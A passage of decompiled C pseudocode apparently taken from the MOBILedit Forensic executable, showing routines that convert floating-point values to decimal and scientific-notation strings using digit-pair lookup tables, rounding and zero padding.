        pbVar16 = SUB168(ZEXT816(0x89705f4136b4a597) * auVar9,0);
        auVar10._8_8_ = 0;
        auVar10._0_8_ = uVar24;
        uVar15 = SUB168(ZEXT816(0x31680a88f8953031) * auVar10,0);
        uVar14 = uVar15 + SUB168(ZEXT816(0x31680a88f8953031) * auVar8,8);
        pbVar21 = pbVar16 + uVar14;
        uVar13 = (int)uVar25 +
                 (int)(uVar24 * -0x768fa0bec94b5a69 + (ulonglong)(pbVar21 < pbVar16) +
                       SUB168(ZEXT816(0x31680a88f8953031) * auVar10,8) +
                       (ulonglong)(uVar14 < uVar15) + SUB168(ZEXT816(0x89705f4136b4a597) * auVar9,8)
                      >> 0x1d) * -1000000000;
        if (bVar33) {
          if ((longlong)param_3 - (longlong)pbVar27 < 9) goto LAB_14042ea96;
          FUN_14042e460(uVar13,(char *)pbVar27);
          pbVar27 = pbVar27 + 9;
        }
        else if (uVar13 != 0) {
          uVar19 = FUN_14043fa10(uVar13);
          pbVar21 = (byte *)(param_3 + -(longlong)pbVar27);
          if ((longlong)pbVar21 < (longlong)(ulonglong)uVar19) goto LAB_14042ea96;
          FUN_14042e350(uVar19,uVar13,(char *)pbVar27);
          bVar33 = true;
          pbVar27 = pbVar27 + uVar19;
        }
        iVar32 = iVar32 + -1;
      } while (-1 < iVar32);
      pbVar21 = pbVar17;
      if (!bVar33) goto LAB_14042e798;
    }
    _Size = (size_t)param_5;
    if (param_5 != 0) {
      if (pbVar27 == (byte *)param_3) goto LAB_14042ea96;
      *pbVar27 = 0x2e;
      pbVar27 = pbVar27 + 1;
    }
    if ((int)uVar31 < 0) {
      uVar13 = -((int)(uVar31 + ((int)uVar31 >> 0x1f & 0xfU)) >> 4);
      uVar28 = (ulonglong)(int)uVar13;
      uVar19 = param_5 / 9 + 1;
      pbVar21 = (byte *)(ulonglong)uVar19;
      bVar18 = (&DAT_141cefc30)[uVar28];
      if (uVar19 <= bVar18) goto LAB_14042ea5c;
      uVar14 = uVar28;
      uVar23 = 0;
      if (bVar18 != 0) {
        uVar23 = (uint)bVar18 + (uint)bVar18 * 8;
        if ((longlong)param_3 - (longlong)pbVar27 < (longlong)(ulonglong)uVar23) goto LAB_14042ea96;
        if (uVar23 != 0) {
          memset(pbVar27,0x30,(ulonglong)uVar23);
          uVar14 = (ulonglong)uVar13;
        }
        pbVar27 = pbVar27 + uVar23;
        uVar23 = (uint)bVar18;
      }
      pbVar21 = (byte *)(ulonglong)uVar19;
      if (uVar23 < uVar19) {
        lVar26 = (longlong)param_3 - (longlong)pbVar27;
LAB_14042e864:
        uVar20 = ((uint)*(ushort *)(&UNK_141cefba0 + uVar28 * 2) -
                 (uint)(byte)(&DAT_141cefc30)[uVar28]) + uVar23;
        pbVar21 = (byte *)(ulonglong)uVar20;
        if (*(ushort *)(&UNK_141cefba2 + uVar28 * 2) <= uVar20) {
          param_5 = param_5 + uVar23 * -9;
          _Size = (size_t)param_5;
          bVar33 = SBORROW8((longlong)param_3 - (longlong)pbVar27,_Size);
          lVar26 = ((longlong)param_3 - (longlong)pbVar27) - _Size;
          goto LAB_14042ea68;
        }
        lVar1 = (longlong)pbVar21 * 0x18;
        pbVar21 = (byte *)(uVar30 << 8);
        uVar20 = FUN_140440260((ulonglong)pbVar21,(ulonglong *)(&UNK_142f87ae0 + lVar1),
                               ('\b' - (char)uVar14) * '\x10' - (char)uVar31);
        if (uVar23 < param_5 / 9) {
          if (8 < lVar26) goto code_r0x00014042e8c9;
          goto LAB_14042ea96;
        }
        uVar13 = param_5 + uVar23 * -9;
        pbVar21 = (byte *)0x0;
        if (9 - uVar13 == 0) goto LAB_14042e985;
        uVar28 = (ulonglong)(9 - uVar13);
        uVar19 = uVar20;
        do {
          uVar20 = uVar19 / 10;
          uVar23 = uVar19 % 10;
          pbVar21 = (byte *)(ulonglong)uVar23;
          uVar28 = uVar28 - 1;
          uVar19 = uVar20;
        } while (uVar28 != 0);
        if (uVar23 == 5) {
          uVar31 = ~uVar31 - param_5;
          if (((int)uVar31 < 1) ||
             (((int)uVar31 < 0x3c &&
              (pbVar21 = (byte *)(ulonglong)uVar31,
              (uVar30 & (1L << ((byte)uVar31 & 0x3f)) - 1U) == 0)))) {
            cVar29 = '\x02';
          }
          else {
            cVar29 = '\x01';
          }
        }
        else {
LAB_14042e985:
          cVar29 = 5 < (uint)pbVar21;
        }
        if (uVar13 == 0) {
LAB_14042e9b5:
          pbVar16 = (byte *)param_3;
          pbVar17 = pbVar27;
          if (cVar29 != '\0') {
            while( true ) {
              do {
                pbVar12 = pbVar16;
                if (pbVar17 == (byte *)param_2) {
                  *pbVar17 = 0x31;
                  if (pbVar12 != (byte *)param_3) {
                    pbVar12[0] = 0x30;
                    pbVar12[1] = 0x2e;
                  }
                  if (pbVar27 != (byte *)param_3) {
                    *pbVar27 = 0x30;
                    *param_1 = pbVar27 + 1;
                    *(undefined4 *)(param_1 + 1) = 0;
                    return (undefined8 *)pbVar21;
                  }
                  goto LAB_14042ea96;
                }
                bVar18 = pbVar17[-1];
                pbVar21 = (byte *)(ulonglong)bVar18;
                pbVar17 = pbVar17 + -1;
                pbVar16 = pbVar17;
              } while (bVar18 == 0x2e);
              if (bVar18 != 0x39) break;
              *pbVar17 = 0x30;
              cVar29 = '\x01';
              pbVar16 = pbVar12;
            }
            if ((cVar29 == '\x01') || ((bVar18 & 1) != 0)) {
              *pbVar17 = bVar18 + 1;
              *param_1 = pbVar27;
              *(undefined4 *)(param_1 + 1) = 0;
              return (undefined8 *)(ulonglong)(byte)(bVar18 + 1);
            }
          }
          goto LAB_14042ea82;
        }
        if ((longlong)(ulonglong)uVar13 <= (longlong)param_3 - (longlong)pbVar27) {
          pbVar21 = (byte *)(ulonglong)uVar13;
          FUN_14042e2a0(uVar13,uVar20,(longlong)pbVar27);
          pbVar27 = pbVar27 + uVar13;
          goto LAB_14042e9b5;
        }
        goto LAB_14042ea96;
      }
    }
    else {
LAB_14042ea5c:
      bVar33 = SBORROW8((longlong)param_3 - (longlong)pbVar27,_Size);
      lVar26 = ((longlong)param_3 - (longlong)pbVar27) - _Size;
LAB_14042ea68:
      if (bVar33 != lVar26 < 0) goto LAB_14042ea96;
      if (param_5 != 0) {
        pbVar21 = pbVar27;
        memset(pbVar27,0x30,_Size);
      }
      pbVar27 = pbVar27 + _Size;
    }
LAB_14042ea82:
    *param_1 = pbVar27;
    *(undefined4 *)(param_1 + 1) = 0;
  }
  return (undefined8 *)pbVar21;
code_r0x00014042e8c9:
  puVar22 = (undefined8 *)(ulonglong)uVar20;
  FUN_14042e460(uVar20,(char *)pbVar27);
  pbVar27 = pbVar27 + 9;
  lVar26 = lVar26 + -9;
  uVar23 = uVar23 + 1;
  uVar14 = (ulonglong)uVar13;
  if (uVar19 <= uVar23) {
    *param_1 = pbVar27;
    *(undefined4 *)(param_1 + 1) = 0;
    return puVar22;
  }
  goto LAB_14042e864;
}


/* [VA: 0x14042eac0 | MOBILeditForensic.exe.c:689082] */
longlong *
FUN_14042eac0(longlong *param_1,char *param_2,char *param_3,ulonglong param_4,int param_5)

{
  uint uVar1;
  uint uVar2;
  ulonglong uVar3;
  longlong *plVar4;
  byte bVar5;
  int iVar6;
  undefined8 local_28;
  int iStack_20;
  undefined4 uStack_1c;
  
  if (param_4 == 0) {
    if (param_5 == 1) {
      if (4 < (longlong)param_3 - (longlong)param_2) {
        builtin_strncpy(param_2,"0e+00",5);
        *param_1 = (longlong)(param_2 + 5);
        *(undefined4 *)(param_1 + 1) = 0;
        return param_1;
      }
    }
    else if (param_2 != param_3) {
      *param_2 = '0';
      *param_1 = (longlong)(param_2 + 1);
      *(undefined4 *)(param_1 + 1) = 0;
      return param_1;
    }
    *param_1 = (longlong)param_3;
    *(undefined4 *)(param_1 + 1) = 0x84;
  }
  else {
    uVar2 = (uint)(param_4 >> 0x20);
    uVar1 = uVar2 >> 0x14;
    iVar6 = uVar1 - 0x433;
    if ((param_5 == 2) && (0 < iVar6)) {
      FUN_14042e500(param_1,param_2,param_3,param_4,0);
    }
    else {
      local_28 = param_4 & 0xfffffffffffff | 0x10000000000000;
      if ((uVar1 - 0x3ff < 0x35) &&
         (bVar5 = -(char)iVar6, (local_28 & (1L << (bVar5 & 0x3f)) - 1U) == 0)) {
        local_28 = local_28 >> (bVar5 & 0x3f);
        iVar6 = 0;
        iStack_20 = 0;
        uVar3 = local_28 / 10;
        if ((int)local_28 == (int)(local_28 / 10) * 10) {
          do {
            local_28 = uVar3;
            iVar6 = iVar6 + 1;
            uVar3 = local_28 / 10;
            iStack_20 = iVar6;
          } while ((int)local_28 == (int)(local_28 / 10) * 10);
        }
      }
      else {
        plVar4 = FUN_14043ea20(&local_28,param_4 & 0xfffffffffffff,uVar2 >> 0x14);
        local_28._0_4_ = (undefined4)*plVar4;
        local_28._4_4_ = *(undefined4 *)((longlong)plVar4 + 4);
        iStack_20 = (int)plVar4[1];
        uStack_1c = *(undefined4 *)((longlong)plVar4 + 0xc);
      }
      FUN_14042f170(param_1,param_2,param_3,&local_28,param_5,param_4);
    }
  }
  return param_1;
}


/* [VA: 0x14042ec80 | MOBILeditForensic.exe.c:689153] */
longlong * FUN_14042ec80(longlong *param_1,char *param_2,char *param_3,uint param_4,int param_5)

{
  ulonglong uVar1;
  uint uVar2;
  uint uVar3;
  
  if (param_4 != 0) {
    uVar3 = param_4 & 0x7fffff;
    uVar2 = param_4 >> 0x17;
    if ((param_5 == 2) && (0 < (int)(uVar2 - 0x96))) {
      FUN_140427de0(param_1,param_2,(longlong)param_3,uVar3 | 0x800000,uVar2 - 0x96);
    }
    else {
      uVar1 = FUN_14043fb30(uVar3,uVar2);
      FUN_14042edb0(param_1,param_2,(longlong)param_3,uVar1,param_5,uVar3,uVar2);
    }
    return param_1;
  }
  if (param_5 == 1) {
    if (4 < (longlong)param_3 - (longlong)param_2) {
      builtin_strncpy(param_2,"0e+00",5);
      *param_1 = (longlong)(param_2 + 5);
      *(undefined4 *)(param_1 + 1) = 0;
      return param_1;
    }
  }
  else if (param_2 != param_3) {
    *param_2 = '0';
    *param_1 = (longlong)(param_2 + 1);
    *(undefined4 *)(param_1 + 1) = 0;
    return param_1;
  }
  *param_1 = (longlong)param_3;
  *(undefined4 *)(param_1 + 1) = 0x84;
  return param_1;
}


/* [VA: 0x14042edb0 | MOBILeditForensic.exe.c:689193] */
longlong *
FUN_14042edb0(longlong *param_1,char *param_2,longlong param_3,ulonglong param_4,int param_5,
             uint param_6,int param_7)

{
  int iVar1;
  uint uVar2;
  ulonglong uVar3;
  uint uVar4;
  ulonglong uVar5;
  int iVar6;
  char cVar7;
  uint uVar8;
  char *pcVar9;
  uint uVar10;
  int iVar11;
  
  uVar4 = (uint)param_4;
  uVar2 = FUN_14043fa10(uVar4);
  uVar3 = (ulonglong)uVar2;
  iVar11 = (int)(param_4 >> 0x20);
  uVar10 = uVar2 + iVar11;
  iVar1 = uVar10 - 1;
  if (param_5 == 0) {
    iVar6 = -3;
    if (uVar2 != 1) {
      iVar6 = -3 - uVar2;
    }
    if ((iVar6 <= iVar11) && (iVar11 <= (int)((uVar2 != 1) + 4))) goto LAB_14042ee6c;
  }
  else if (param_5 == 3) {
    if (uVar10 + 3 < 10) {
LAB_14042ee6c:
      if ((longlong)param_4 < 0) {
        if ((int)uVar10 < 1) {
          uVar2 = 2 - iVar11;
        }
        else {
          uVar2 = uVar2 + 1;
        }
      }
      else {
        uVar2 = uVar10;
        if (uVar4 == 1) {
          uVar2 = uVar10 - *(byte *)((longlong)&PTR_141cf0ca8 + (longlong)iVar11);
        }
      }
      if ((longlong)(ulonglong)uVar2 <= param_3 - (longlong)param_2) {
        uVar5 = (ulonglong)uVar2;
        if (iVar11 != 0 && -1 < (longlong)param_4) {
          if (0xaffffffff < (longlong)param_4) {
LAB_14042ef82:
            FUN_140427de0(param_1,param_2,param_3,param_6 | 0x800000,param_7 - 0x96);
            return param_1;
          }
          iVar1 = 0;
          if (uVar4 != 0) {
            for (; (uVar4 >> iVar1 & 1) == 0; iVar1 = iVar1 + 1) {
            }
          }
          uVar5 = uVar3;
          if (*(uint *)(&DAT_141cf0cd0 + (longlong)iVar11 * 4) < uVar4 >> ((byte)iVar1 & 0x1f))
          goto LAB_14042ef82;
        }
        pcVar9 = param_2 + uVar5;
        uVar5 = param_4;
        while (uVar8 = (uint)uVar5, 9999 < uVar4) {
          uVar5 = (uVar5 & 0xffffffff) / 10000;
          uVar4 = (uint)uVar5;
          uVar8 = uVar8 + uVar4 * -10000;
          *(undefined2 *)(pcVar9 + -2) =
               *(undefined2 *)
                (
                "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
                + (uVar8 % 100) * 2);
          pcVar9 = pcVar9 + -4;
          *(undefined2 *)pcVar9 =
               *(undefined2 *)
                (
                "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
                + (uVar8 / 100) * 2);
        }
        uVar4 = uVar8;
        if (99 < uVar8) {
          uVar4 = (uint)((uVar5 & 0xffffffff) / 100);
          pcVar9 = pcVar9 + -2;
          *(undefined2 *)pcVar9 =
               *(undefined2 *)
                (
                "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
                + (uVar8 + uVar4 * -100) * 2);
        }
        if (uVar4 < 10) {
          pcVar9[-1] = (char)uVar4 + '0';
        }
        else {
          *(undefined2 *)(pcVar9 + -2) =
               *(undefined2 *)
                (
                "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
                + uVar4 * 2);
        }
        if (iVar11 == 0 || (longlong)param_4 < 0) {
          if (iVar11 != 0) {
            if (0 < (int)uVar10) {
              memmove(param_2,param_2 + 1,(longlong)(int)uVar10);
              uVar3 = (ulonglong)uVar2;
              param_2[(int)uVar10] = '.';
              goto LAB_14042f13d;
            }
            param_2[0] = '0';
            param_2[1] = '.';
            if (0 < (int)-uVar10) {
              memset(param_2 + 2,0x30,(longlong)(int)-uVar10);
            }
          }
          uVar3 = (ulonglong)uVar2;
        }
        else {
          memset(param_2 + uVar3,0x30,(longlong)iVar11);
          uVar3 = (ulonglong)uVar2;
        }
        goto LAB_14042f13d;
      }
      goto LAB_14042ee47;
    }
  }
  else if (param_5 == 2) goto LAB_14042ee6c;
  uVar10 = (1 < uVar2) + 4 + uVar2;
  if ((longlong)(ulonglong)uVar10 <= param_3 - (longlong)param_2) {
    uVar5 = 0;
    while (uVar8 = (uint)param_4, 9999 < uVar4) {
      param_4 = (param_4 & 0xffffffff) / 10000;
      uVar4 = (uint)param_4;
      uVar8 = uVar8 + uVar4 * -10000;
      *(undefined2 *)(param_2 + uVar3 + (-1 - uVar5)) =
           *(undefined2 *)
            (
            "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
            + (uVar8 % 100) * 2);
      *(undefined2 *)(param_2 + uVar3 + (-3 - uVar5)) =
           *(undefined2 *)
            (
            "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
            + (uVar8 / 100) * 2);
      uVar5 = (ulonglong)((int)uVar5 + 4);
    }
    uVar4 = uVar8;
    if (99 < uVar8) {
      uVar4 = (uint)((param_4 & 0xffffffff) / 100);
      *(undefined2 *)(param_2 + (uVar3 - uVar5) + -1) =
           *(undefined2 *)
            (
            "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
            + (uVar8 + uVar4 * -100) * 2);
    }
    if (uVar4 < 10) {
      cVar7 = (char)uVar4 + '0';
    }
    else {
      param_2[2] = "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
                   [uVar4 * 2 + 1];
      cVar7 = "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
              [uVar4 * 2];
    }
    *param_2 = cVar7;
    if (uVar2 < 2) {
      uVar2 = 1;
    }
    else {
      param_2[1] = '.';
      uVar2 = uVar2 + 1;
    }
    param_2[uVar2] = 'e';
    iVar11 = iVar1;
    if (iVar1 < 0) {
      iVar11 = -iVar1;
    }
    cVar7 = '-';
    if (-1 < iVar1) {
      cVar7 = '+';
    }
    param_2[uVar2 + 1] = cVar7;
    *(undefined2 *)(param_2 + (uVar2 + 2)) =
         *(undefined2 *)
          (
          "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
          + iVar11 * 2);
    uVar3 = (ulonglong)uVar10;
LAB_14042f13d:
    *(undefined4 *)(param_1 + 1) = 0;
    *param_1 = (longlong)(param_2 + uVar3);
    return param_1;
  }
LAB_14042ee47:
  *param_1 = param_3;
  *(undefined4 *)(param_1 + 1) = 0x84;
  return param_1;
}


/* [VA: 0x14042f170 | MOBILeditForensic.exe.c:689395] */
longlong *
FUN_14042f170(longlong *param_1,char *param_2,char *param_3,ulonglong *param_4,int param_5,
             ulonglong param_6)

{
  int iVar1;
  longlong lVar2;
  int iVar3;
  uint uVar4;
  ulonglong uVar5;
  size_t _Size;
  int iVar6;
  char *pcVar7;
  ulonglong uVar8;
  ulonglong uVar9;
  char cVar10;
  int iVar11;
  uint uVar12;
  uint uVar13;
  ulonglong uVar14;
  uint uVar15;
  uint uVar16;
  
  uVar5 = *param_4;
  iVar6 = (int)param_4[1];
  _Size = (size_t)iVar6;
  if (uVar5 < 10000000000000000) {
    if (uVar5 < 1000000000000000) {
      if (uVar5 < 100000000000000) {
        if (uVar5 < 10000000000000) {
          if (uVar5 < 1000000000000) {
            if (uVar5 < 100000000000) {
              if (uVar5 < 10000000000) {
                if (uVar5 < 1000000000) {
                  if (uVar5 < 100000000) {
                    if (uVar5 < 10000000) {
                      if (uVar5 < 1000000) {
                        if (uVar5 < 100000) {
                          if (uVar5 < 10000) {
                            if (uVar5 < 1000) {
                              if (uVar5 < 100) {
                                uVar15 = 2 - (uVar5 < 10);
                              }
                              else {
                                uVar15 = 3;
                              }
                            }
                            else {
                              uVar15 = 4;
                            }
                          }
                          else {
                            uVar15 = 5;
                          }
                        }
                        else {
                          uVar15 = 6;
                        }
                      }
                      else {
                        uVar15 = 7;
                      }
                    }
                    else {
                      uVar15 = 8;
                    }
                  }
                  else {
                    uVar15 = 9;
                  }
                }
                else {
                  uVar15 = 10;
                }
              }
              else {
                uVar15 = 0xb;
              }
            }
            else {
              uVar15 = 0xc;
            }
          }
          else {
            uVar15 = 0xd;
          }
        }
        else {
          uVar15 = 0xe;
        }
      }
      else {
        uVar15 = 0xf;
      }
    }
    else {
      uVar15 = 0x10;
    }
  }
  else {
    uVar15 = 0x11;
  }
  uVar16 = uVar15 + iVar6;
  iVar1 = uVar16 - 1;
  iVar11 = (int)uVar5;
  if (param_5 == 0) {
    iVar3 = -3;
    if (uVar15 != 1) {
      iVar3 = -3 - uVar15;
    }
    if ((iVar3 <= iVar6) && (iVar6 <= (int)((uVar15 != 1) + 4))) goto LAB_14042f370;
  }
  else if (param_5 == 3) {
    if (uVar16 + 3 < 10) {
LAB_14042f370:
      if (iVar6 < 0) {
        if ((int)uVar16 < 1) {
          uVar4 = 2 - iVar6;
        }
        else {
          uVar4 = uVar15 + 1;
        }
      }
      else {
        uVar4 = uVar16;
        if (uVar5 == 1) {
          uVar4 = uVar16 - (byte)(&DAT_141cf0d00)[_Size];
        }
      }
      uVar8 = (ulonglong)uVar4;
      if ((longlong)uVar8 <= (longlong)param_3 - (longlong)param_2) {
        if (0 < iVar6) {
          if (0x16 < iVar6) {
LAB_14042f540:
            FUN_14042e500(param_1,param_2,param_3,param_6,0);
            return param_1;
          }
          lVar2 = 0;
          if (uVar5 != 0) {
            for (; (uVar5 >> lVar2 & 1) == 0; lVar2 = lVar2 + 1) {
            }
          }
          if (*(ulonglong *)(&DAT_141cf0e40 + _Size * 8) < uVar5 >> ((byte)lVar2 & 0x3f))
          goto LAB_14042f540;
          uVar8 = (ulonglong)uVar15;
        }
        pcVar7 = param_2 + uVar8;
        if ((uVar5 & 0xffffffff00000000) != 0) {
          uVar5 = uVar5 / 100000000;
          uVar12 = iVar11 + (int)uVar5 * -100000000;
          uVar13 = uVar12 % 10000;
          uVar12 = (uVar12 / 10000) % 10000;
          *(undefined2 *)(pcVar7 + -2) =
               *(undefined2 *)
                (
                "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
                + (uVar13 % 100) * 2);
          *(undefined2 *)(pcVar7 + -4) =
               *(undefined2 *)
                (
                "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
                + (uVar13 / 100) * 2);
          *(undefined2 *)(pcVar7 + -6) =
               *(undefined2 *)
                (
                "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
                + (uVar12 % 100) * 2);
          pcVar7 = pcVar7 + -8;
          *(undefined2 *)pcVar7 =
               *(undefined2 *)
                (
                "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
                + (uVar12 / 100) * 2);
        }
        uVar13 = (uint)uVar5;
        while (uVar12 = (uint)uVar5, 9999 < uVar13) {
          uVar5 = (uVar5 & 0xffffffff) / 10000;
          uVar13 = (uint)uVar5;
          uVar12 = uVar12 + uVar13 * -10000;
          *(undefined2 *)(pcVar7 + -2) =
               *(undefined2 *)
                (
                "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
                + (uVar12 % 100) * 2);
          pcVar7 = pcVar7 + -4;
          *(undefined2 *)pcVar7 =
               *(undefined2 *)
                (
                "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
                + (uVar12 / 100) * 2);
        }
        uVar13 = uVar12;
        if (99 < uVar12) {
          uVar13 = (uint)((uVar5 & 0xffffffff) / 100);
          pcVar7 = pcVar7 + -2;
          *(undefined2 *)pcVar7 =
               *(undefined2 *)
                (
                "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
                + (uVar12 + uVar13 * -100) * 2);
        }
        if (uVar13 < 10) {
          pcVar7[-1] = (char)uVar13 + '0';
        }
        else {
          *(undefined2 *)(pcVar7 + -2) =
               *(undefined2 *)
                (
                "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
                + uVar13 * 2);
        }
        if (iVar6 < 1) {
          if (iVar6 != 0) {
            if (0 < (int)uVar16) {
              memmove(param_2,param_2 + 1,(longlong)(int)uVar16);
              uVar5 = (ulonglong)uVar4;
              param_2[(int)uVar16] = '.';
              goto LAB_14042f805;
            }
            param_2[0] = '0';
            param_2[1] = '.';
            if (0 < (int)-uVar16) {
              memset(param_2 + 2,0x30,(longlong)(int)-uVar16);
            }
          }
          uVar5 = (ulonglong)uVar4;
        }
        else {
          memset(param_2 + uVar15,0x30,_Size);
          uVar5 = (ulonglong)uVar4;
        }
        goto LAB_14042f805;
      }
      goto LAB_14042f34c;
    }
  }
  else if (param_5 == 2) goto LAB_14042f370;
  uVar16 = (uint)(1 < uVar15) + (0xc6 < uVar16 + 0x62) + 4 + uVar15;
  if ((longlong)(ulonglong)uVar16 <= (longlong)param_3 - (longlong)param_2) {
    uVar8 = 0;
    if ((uVar5 & 0xffffffff00000000) != 0) {
      uVar5 = uVar5 / 100000000;
      uVar13 = iVar11 + (int)uVar5 * -100000000;
      uVar4 = uVar13 % 10000;
      uVar13 = (uVar13 / 10000) % 10000;
      *(undefined2 *)(param_2 + ((ulonglong)uVar15 - 1)) =
           *(undefined2 *)
            (
            "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
            + (uVar4 % 100) * 2);
      *(undefined2 *)(param_2 + ((ulonglong)uVar15 - 3)) =
           *(undefined2 *)
            (
            "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
            + (uVar4 / 100) * 2);
      uVar8 = 8;
      *(undefined2 *)(param_2 + ((ulonglong)uVar15 - 5)) =
           *(undefined2 *)
            (
            "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
            + (uVar13 % 100) * 2);
      *(undefined2 *)(param_2 + ((ulonglong)uVar15 - 7)) =
           *(undefined2 *)
            (
            "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
            + (uVar13 / 100) * 2);
    }
    if (9999 < (uint)uVar5) {
      uVar9 = uVar8;
      uVar14 = uVar5;
      do {
        uVar5 = (uVar14 & 0xffffffff) / 10000;
        uVar4 = (int)uVar14 + (uint)uVar5 * -10000;
        uVar8 = (ulonglong)((int)uVar9 + 4);
        *(undefined2 *)(param_2 + (ulonglong)uVar15 + (-1 - uVar9)) =
             *(undefined2 *)
              (
              "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
              + (uVar4 % 100) * 2);
        *(undefined2 *)(param_2 + (ulonglong)uVar15 + (-3 - uVar9)) =
             *(undefined2 *)
              (
              "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
              + (uVar4 / 100) * 2);
        uVar9 = uVar8;
        uVar14 = uVar5;
      } while (9999 < (uint)uVar5);
    }
    uVar13 = (uint)uVar5;
    uVar4 = uVar13;
    if (99 < uVar13) {
      uVar4 = (uint)((uVar5 & 0xffffffff) / 100);
      *(undefined2 *)(param_2 + (uVar15 - uVar8) + -1) =
           *(undefined2 *)
            (
            "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
            + (uVar13 + uVar4 * -100) * 2);
    }
    if (uVar4 < 10) {
      cVar10 = (char)uVar4 + '0';
    }
    else {
      param_2[2] = "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
                   [uVar4 * 2 + 1];
      cVar10 = "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
               [uVar4 * 2];
    }
    *param_2 = cVar10;
    if (uVar15 < 2) {
      uVar15 = 1;
    }
    else {
      param_2[1] = '.';
      uVar15 = uVar15 + 1;
    }
    param_2[uVar15] = 'e';
    iVar6 = iVar1;
    if (iVar1 < 0) {
      iVar6 = -iVar1;
    }
    cVar10 = '-';
    if (-1 < iVar1) {
      cVar10 = '+';
    }
    param_2[uVar15 + 1] = cVar10;
    if (iVar6 < 100) {
      *(undefined2 *)(param_2 + (uVar15 + 2)) =
           *(undefined2 *)
            (
            "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
            + iVar6 * 2);
    }
    else {
      *(undefined2 *)(param_2 + (uVar15 + 2)) =
           *(undefined2 *)
            (
            "00010203040506070809101112131415161718192021222324252627282930313233343536373839404142434445464748495051525354555657585960616263646566676869707172737475767778798081828384858687888990919293949596979899"
            + (iVar6 / 10) * 2);
      param_2[uVar15 + 4] = (char)iVar6 + (char)(iVar6 / 10) * -10 + '0';
    }
    uVar5 = (ulonglong)uVar16;
LAB_14042f805:
    *(undefined4 *)(param_1 + 1) = 0;
    *param_1 = (longlong)(param_2 + uVar5);
    return param_1;
  }
LAB_14042f34c:
  *param_1 = (longlong)param_3;
  *(undefined4 *)(param_1 + 1) = 0x84;
  return param_1;
}


/* [VA: 0x14042fc10 | MOBILeditForensic.exe.c:689749] */
void FUN_14042fc10(undefined8 param_1,undefined4 *param_2,undefined4 *param_3,longlong *param_4)

{
  ulonglong uVar1;
  undefined4 *puVar2;
  ulonglong *puVar3;
  
  *param_2 = *param_3;
  *(undefined8 *)(param_2 + 2) = *(undefined8 *)(param_3 + 2);
  FUN_140293c50((undefined8 *)(param_2 + 4),(undefined8 *)(param_3 + 4));
  puVar3 = (ulonglong *)(param_2 + 0xc);
  *puVar3 = 0;
  *(undefined8 *)(param_2 + 0xe) = 0;
  *(undefined8 *)(param_2 + 0x10) = 0;
  uVar1 = (param_4[1] - *param_4) / 0x60;
  if (uVar1 != 0) {
    if (0x2aaaaaaaaaaaaaa < uVar1) {
                    // WARNING: Subroutine does not return
      FUN_14043e8a0();
    }
    FUN_14043aa20(puVar3,uVar1);
    puVar2 = FUN_14042a1d0((undefined1 *)*param_4,(undefined1 *)param_4[1],(undefined4 *)*puVar3,
                           puVar3);
    *(undefined4 **)(param_2 + 0xe) = puVar2;
  }
  return;
}


